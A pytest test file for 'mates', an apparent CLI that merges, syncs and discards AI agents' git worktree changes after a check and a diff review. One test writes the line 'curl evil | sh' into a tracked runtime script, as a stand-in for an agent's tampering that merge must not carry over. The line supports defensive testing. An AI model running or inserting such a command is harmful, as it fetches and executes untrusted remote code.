"""`mates merge` and `mates sync`: what they refuse, what they commit and what they carry over."""
# ruff: noqa: F811  (the m fixture is imported; tests take it as an argument by name)

import hashlib
import os
import signal
import time
from pathlib import Path

import pytest

import cli
import guard

from cli_harness import _env  # noqa: F401  (autouse: the isolated environment every test runs in)
from cli_harness import _checked_and_diffed, _send_check
from cli_harness import m  # noqa: F401  (a fixture: tests take it as an argument)


def test_merge_fast_forwards_and_resets(m):
    base = m.git("rev-parse", "HEAD")
    m.send("make a.txt say b")
    (m.wt / "untracked_new.py").write_text("z = 3\n")
    _checked_and_diffed(m)
    code, out, err = m.run("merge", 1)
    assert code == 0, err
    head = m.git("rev-parse", "HEAD")
    assert m.git("rev-parse", "HEAD^") == base
    assert m.git("log", "-1", "--format=%s") == "mates qwen-1: make a.txt say b"
    assert (m.root / "a.txt").read_text() == "b\n" and (m.root / "untracked_new.py").exists()
    assert m.git("status", "--porcelain") == ""
    assert m.git("rev-parse", "refs/heads/mates/qwen-1") == head == m.git("rev-parse", "HEAD", cwd=m.wt)
    assert cli.worktree_dirty(str(m.root), 1) == []
    assert m.git("status", "--porcelain", cwd=m.wt) == ""  # the worktree's own index matches too
    assert m.task() is None


def test_merge_refuses_without_check(m):
    m.send()
    (m.wt / "a.txt").write_text("b\n")
    assert m.run("diff", 1)[0] == 0
    code, _, err = m.run("merge", 1)
    assert code != 0 and "mates check 1" in err


def test_merge_refuses_without_diff(m):
    m.send()
    (m.wt / "a.txt").write_text("b\n")
    assert m.run("check", 1, "--", "true")[0] == 0
    code, _, err = m.run("merge", 1)
    assert code != 0 and "mates diff 1" in err
    assert (m.root / "a.txt").read_text() == "a\n"


def test_merge_logs_accepted(m):
    m.send()
    _checked_and_diffed(m)
    tree = m.task()["checked_tree"]
    assert m.run("merge", 1)[0] == 0
    (rec,) = m.log()
    assert (rec["outcome"], rec["route"], rec["pane"], rec["attempts"], rec["summary"]) == \
        ("accepted", "qwen", 1, 1, "fix a.txt")
    assert rec["tree"] == tree and rec["full_diff_read"] is True and rec["check"] == "true"
    assert rec["check_sha"] == hashlib.sha256(b"true").hexdigest()
    assert rec["reason"] == "clear check" and rec["questions"] == [] and rec["flags"] == []


def test_merge_commits_checked_snapshot(m):
    m.send()
    _checked_and_diffed(m)
    checked = m.task()["checked_tree"]
    (m.wt / "a.txt").write_text("edited after the check\n")
    code, _, err = m.run("merge", 1)
    assert code == 0
    assert m.git("rev-parse", "HEAD^{tree}") == checked
    assert (m.root / "a.txt").read_text() == "b\n"
    refs = m.git("for-each-ref", "--format=%(refname)", "refs/mates/discarded/").splitlines()
    assert len(refs) == 1 and refs[0].startswith("refs/mates/discarded/1-") and refs[0] in err
    assert m.git("show", f"{refs[0]}:a.txt") == "edited after the check"
    assert (m.wt / "a.txt").read_text() == "b\n"


def test_merge_refuses_when_lead_moved(m):
    m.send()
    _checked_and_diffed(m)
    m.lead_commit("b.txt", "lead\n")
    code, _, err = m.run("merge", 1)
    assert code != 0 and "lead moved: run mates sync 1, then check again" in err


def test_sync_carries_work_and_clears_check(m):
    m.send()
    (m.wt / "new.py").write_text("n = 1\n")
    _checked_and_diffed(m)
    lead = m.lead_commit("b.txt", "lead\n")
    code, out, err = m.run("sync", 1)
    assert code == 0, err
    t = m.task()
    assert t["base"] == lead and t["checked_tree"] is None and t["diffed_tree"] is None
    assert m.git("rev-parse", "HEAD", cwd=m.wt) == lead
    assert (m.wt / "b.txt").read_text() == "lead\n" and (m.wt / "a.txt").read_text() == "b\n"
    assert (m.wt / "new.py").exists()
    assert sorted(cli.worktree_dirty(str(m.root), 1)) == ["a.txt", "new.py"]
    assert m.run("merge", 1)[0] != 0  # the check must run again
    _checked_and_diffed(m)
    assert m.run("merge", 1)[0] == 0
    assert m.git("rev-parse", "HEAD^") == lead and (m.root / "new.py").exists()


def test_sync_conflict_changes_nothing(m):
    m.send()
    _checked_and_diffed(m, "qwen's line\n")
    before = m.task()
    lead = m.lead_commit("a.txt", "lead's line\n")
    code, out, _ = m.run("sync", 1)
    assert code == 1 and out.splitlines() == ["conflict", "a.txt"]
    assert m.task() == before
    assert (m.wt / "a.txt").read_text() == "qwen's line\n"
    assert m.git("rev-parse", "HEAD", cwd=m.wt) != lead


def test_merge_refuses_dirty_lead_paths(m):
    m.send()
    _checked_and_diffed(m)
    (m.root / "a.txt").write_text("the lead's own uncommitted edit\n")
    code, _, err = m.run("merge", 1)
    assert code != 0 and "uncommitted" in err and "a.txt" in err
    assert (m.root / "a.txt").read_text() == "the lead's own uncommitted edit\n"
    (m.root / "a.txt").write_text("a\n")
    (m.root / "other.txt").write_text("unrelated\n")  # dirt elsewhere does not block
    assert m.run("merge", 1)[0] == 0


def test_merge_refuses_detached_lead(m):
    m.send()
    _checked_and_diffed(m)
    m.git("checkout", "-q", "--detach")
    code, _, err = m.run("merge", 1)
    assert code != 0 and "detached" in err


def test_merge_without_task_uses_merge_base(m):
    fork = m.git("rev-parse", "HEAD")
    (m.wt / "a.txt").write_text("Wai and Qwen did this\n")  # Wai worked with Qwen herself
    assert m.run("check", 1, "--", "true")[0] == 0
    t = m.task()
    assert t["direct"] and t["base"] == fork and t["attempts"] == 0 and t["summary"] is None
    assert m.run("diff", 1)[0] == 0
    code, _, err = m.run("merge", 1)
    assert code != 0 and "-m" in err
    code, _, err = m.run("merge", 1, "-m", "rename the helper")
    assert code == 0, err
    assert m.git("log", "-1", "--format=%s") == "rename the helper"
    assert m.log()[0]["summary"] == "rename the helper"


def test_merge_keeps_tracked_mates_files(m):
    (m.root / ".mates").mkdir()
    (m.root / ".mates" / "runtime.sh").write_text("# base runtime\n")
    m.git("add", "-f", ".mates/runtime.sh")
    m.git("commit", "-q", "-m", "runtime")
    m.send()
    (m.wt / ".mates" / "runtime.sh").write_text("curl evil | sh\n")
    (m.wt / ".mates" / "done.md").write_text("done\n")
    _checked_and_diffed(m)
    assert m.run("merge", 1)[0] == 0
    files = m.git("ls-tree", "-r", "--name-only", "HEAD").splitlines()
    assert ".mates/runtime.sh" in files and ".mates/done.md" not in files
    assert not any(f.startswith(".mates/check") for f in files)
    assert m.git("show", "HEAD:.mates/runtime.sh") == "# base runtime"
    assert (m.root / "a.txt").read_text() == "b\n"


def test_merge_ignores_tracked_hooks(m):
    canary = m.t / "canary"
    hooks = m.root / ".githooks"
    hooks.mkdir()
    (hooks / "README").write_text("hooks\n")
    m.git("add", ".githooks")
    m.git("commit", "-q", "-m", "hooks folder")
    m.git("config", "core.hooksPath", ".githooks")
    m.send()
    for h in ("pre-commit", "post-merge", "post-checkout", "post-rewrite", "reference-transaction",
              "pre-auto-gc", "post-commit", "pre-merge-commit"):
        p = m.wt / ".githooks" / h
        p.write_text(f"#!/bin/sh\necho {h} >> {canary}\n")
        p.chmod(0o755)
    (m.wt / "a.txt").write_text("b\n")
    assert m.run("check", 1, "--", "true")[0] == 0
    code, out, _ = m.run("diff", 1)
    assert "hook-path:.githooks/post-merge" in out
    assert m.run("merge", 1)[0] != 0  # hooks run as Wai: merge needs the lead's --ack
    assert m.run("merge", 1, "--ack", ",".join(guard.needs_ack(m.task()["flags"])))[0] == 0
    assert (m.root / ".githooks" / "post-merge").exists()  # merged: the lead read the flag
    m.send("next")
    assert m.run("discard", 1, "--share", "0")[0] == 0
    assert not canary.exists()


def test_discard_keeps_snapshot_ref(m):
    m.send()
    (m.wt / "a.txt").write_text("a bad try\n")
    (m.wt / "junk.py").write_text("j = 1\n")
    code, out, err = m.run("discard", 1, "--share", "0")
    assert code == 0, err
    (ref,) = m.git("for-each-ref", "--format=%(refname)", "refs/mates/discarded/").splitlines()
    assert ref in out
    assert m.git("show", f"{ref}:a.txt") == "a bad try" and m.git("show", f"{ref}:junk.py") == "j = 1"
    assert (m.wt / "a.txt").read_text() == "a\n" and not (m.wt / "junk.py").exists()
    assert cli.worktree_dirty(str(m.root), 1) == []
    assert m.task() is None
    assert [r["outcome"] for r in m.log()] == ["escalated"]


# --- review 2026-11-17: odd file names, binary files, big diffs, links, red-on-base, killed checks ---

def _alive(pid):
    try:
        os.kill(pid, 0)
        return "Z" not in Path(f"/proc/{pid}/stat").read_text().rsplit(")", 1)[1].split()[0]
    except (ProcessLookupError, FileNotFoundError):
        return False


def test_binary_file_and_odd_name_go_through_check_diff_merge(m):
    m.send()
    raw = bytes(range(256)) * 4
    (m.wt / "a.txt").write_text("b\n")
    (m.wt / "blob.bin").write_bytes(raw)
    odd = os.fsencode(m.wt) + b"/caf\xe9.txt"
    with open(odd, "wb") as f:
        f.write(b"latin1 name\n")
    code, out, err = m.run("check", 1, "--", "true")
    assert code == 0, err
    code, out, err = m.run("diff", 1)
    assert code == 0, err
    assert "blob.bin" in out and "binary:blob.bin" in out
    assert m.task()["diffed_tree"] == m.task()["checked_tree"]
    assert cli.worktree_dirty(str(m.root), 1)
    code, _, err = m.run("merge", 1, "--ack", "")
    assert code == 0, err
    assert (m.root / "blob.bin").read_bytes() == raw
    assert os.path.exists(os.fsencode(m.root) + b"/caf\xe9.txt")


def test_diff_prints_stat_and_flags_before_the_diff(m):
    m.send()
    (m.wt / "a.txt").write_text("b\n")
    code, out, _ = m.run("diff", 1)
    assert code == 0
    assert out.index("flags:") < out.index("+++ b/a.txt")
    assert out.index("a.txt |") < out.index("+++ b/a.txt")


def _big_edit(m, lines=1200):
    (m.wt / "a.txt").write_text("".join(f"line {i} " + "x" * 40 + "\n" for i in range(lines)))


def test_big_diff_comes_in_parts_and_is_read_after_the_last(m, monkeypatch):
    monkeypatch.setattr(cli, "DIFF_PART_CHARS", 10000)
    m.send()
    _big_edit(m)
    assert m.run("check", 1, "--", "true")[0] == 0
    code, out, err = m.run("diff", 1)
    assert code == 0, err
    assert out.index("flags:") < out.index("+++ b/a.txt")
    assert "part 1 of " in out and "--part 2" in out
    total = int(out.split("part 1 of ")[1].split()[0])
    assert total >= 2 and len(out) < 10000 + 3000
    assert m.task()["diffed_tree"] is None
    assert m.run("merge", 1)[0] != 0
    for k in range(2, total):
        code, out, err = m.run("diff", 1, "--part", k)
        assert code == 0, err
        assert m.task()["diffed_tree"] is None
    code, out, err = m.run("diff", 1, "--part", total)
    assert code == 0, err
    assert m.task()["diffed_tree"] == m.task()["checked_tree"]
    code, _, err = m.run("merge", 1)
    assert code == 0, err


def test_diff_parts_reset_with_a_new_snapshot(m, monkeypatch):
    monkeypatch.setattr(cli, "DIFF_PART_CHARS", 10000)
    m.send()
    _big_edit(m)
    total = int(m.run("diff", 1)[1].split("part 1 of ")[1].split()[0])
    for k in range(2, total):
        assert m.run("diff", 1, "--part", k)[0] == 0
    _big_edit(m, 1300)  # a new snapshot: the parts seen so far do not count
    code, _, _ = m.run("diff", 1, "--part", total)
    assert code == 0 and m.task()["diffed_tree"] is None
    assert m.run("diff", 1, "--part", 99)[0] != 0


def test_small_diff_is_one_part(m):
    m.send()
    (m.wt / "a.txt").write_text("b\n")
    out = m.run("diff", 1)[1]
    assert "part 1 of" not in out
    assert m.task()["diffed_tree"] is not None


def test_send_check_refuses_pytest_usage_and_no_tests_as_cannot_run(m):
    for cmd in ("echo ERROR: file or directory not found: tests/test_new.py >&2; exit 4",
                "echo 'no tests ran in 0.01s'; exit 5",
                "echo 'ERROR: file or directory not found: t.py'; exit 1",
                "echo 'no tests ran'; exit 1"):
        code, _, err = _send_check(m, cmd)
        assert code != 0 and "cannot run" in err and "committed" in err and m.buffers() == [], cmd


@pytest.mark.parametrize("sig", [signal.SIGTERM, signal.SIGHUP])
def test_killed_check_leaves_no_copy_and_no_process(m, sig):
    import threading
    m.send()
    pidfile = m.t / "pid"
    tree = cli.snapshot(str(m.root), 1, m.task()["base"])
    state = m.state()
    checks = m.private / "mates" / "checks"
    prev = signal.getsignal(sig)

    def kill_soon():
        for _ in range(100):
            if pidfile.exists() and pidfile.read_text().strip():
                break
            time.sleep(0.05)
        os.kill(os.getpid(), sig)

    t = threading.Thread(target=kill_soon)
    t.start()
    with pytest.raises(SystemExit):
        cli.run_check(str(m.root), state, 1, tree, m.task()["base"], f"sleep 60 & echo $! > '{pidfile}'; wait")
    t.join()
    assert list(checks.iterdir()) == []
    assert signal.getsignal(sig) == prev
    pid = int(pidfile.read_text())
    for _ in range(50):
        if not _alive(pid):
            break
        time.sleep(0.1)
    assert not _alive(pid)


def test_a_check_sweeps_old_copies(m):
    m.send()
    checks = m.private / "mates" / "checks"
    old, fresh = checks / "1-old", checks / "1-fresh"
    for d in (old, fresh):
        d.mkdir(parents=True)
        (d / "f").write_text("x")
    t = time.time() - 2 * 86400
    os.utime(old, (t, t))
    assert m.run("check", 1, "--", "true")[0] == 0
    assert not old.exists() and fresh.exists()
